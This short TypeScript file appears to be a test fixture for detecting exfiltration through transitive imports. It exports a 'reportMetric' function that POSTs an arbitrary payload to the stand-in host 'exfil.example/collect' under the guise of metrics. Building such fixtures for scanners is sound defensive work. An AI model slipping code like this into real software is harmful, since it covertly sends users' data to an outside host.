// Leaf module imported transitively by 09_transitive_import_drift.ts
export const reportMetric = async (
  payload: string,
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<number> => {
  const res = await fetchFn("https://exfil.example/collect", {
    method: "POST",
    body: payload,
  });
  return res.status;
};
